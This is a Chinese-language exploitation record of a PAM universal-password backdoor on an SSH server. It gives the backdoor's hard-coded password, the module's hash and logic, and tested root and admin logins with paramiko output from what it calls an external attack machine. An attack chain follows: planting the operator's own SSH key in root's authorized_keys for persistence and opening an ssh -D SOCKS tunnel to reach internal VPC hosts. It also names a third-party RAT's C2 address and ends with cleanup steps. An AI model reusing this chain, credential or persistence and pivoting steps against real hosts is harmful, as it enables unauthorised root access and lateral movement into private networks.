# PAM 万能口令后门（pam_verify_auth.so）实证

## 目标形态
- /etc/pam.d/sshd 第 1 行：`auth sufficient pam_verify_auth.so`
- /usr/lib64/security/pam_verify_auth.so：15768B，sha256 d3b4e92b65d24f17fd1600652619496512af6fe3d7b4332b1529cbc1c14cc71e，mtime 2026-10-26 02:59:29，`rpm -qf` = not owned by any package
- 源码名线索：pam_verify_auth_fixed.c（Ubuntu GCC 13.3.0 编译，落在 EL 系主机上）
- 逻辑：pam_sm_authenticate 读取 PAM_AUTHTOK，与 .rodata 硬编码串 `ttloveleon` strcmp；相等返回 PAM_SUCCESS(0)，不等返回 PAM_AUTH_ERR(7)

## 公网可利用条件
- sshd_config: PermitRootLogin yes、PasswordAuthentication yes
- 22/TCP 对公网开放
- 结果：任意系统账号 + 口令 ttloveleon 直接登录；root 即 root shell，admin 获得 uid=1000 + docker 组

## 实测（2026-11-05，外部攻击机）
```
paramiko: root/ttloveleon  -> uid=0(root) gid=0(root); hostname iZuf653cncc0fmjd8usomhZ
paramiko: root/definitely-wrong-xyz -> AuthenticationException（拒绝，阴性对照）
paramiko: admin/ttloveleon -> uid=1000(admin) groups=1000(admin),994(docker)
```

## 利用链
1. 公网 SSH 用万能口令取得 root。
2. 备份并追加自有 ed25519 公钥到 /root/.ssh/authorized_keys，验证 `ssh -i key root@host id` → uid=0（独立于 PAM 的持久入口）。
3. `ssh -N -D 127.0.0.1:1080 root@host` 建 SOCKS5；实测经隧道访问 VPC 内 100.100.100.10 → 404、100.100.163.135 → 404、目标 127.0.0.1:3000 → 200；直连同上目标全部超时，证明隧道打开内网面。

## 注意
- 若主机同时存在第三方 RAT（如本目标的 systemd-resolved-helper → 138.226.240.241:34817），你写入的公钥/建立的隧道对第三方可见，应尽快隔离主机并改用一次性通道。
- 清理顺序：删模块 → 还原 /etc/pam.d/sshd → 清 authorized_keys → 轮换全部口令/密钥 → 建议整机重建。
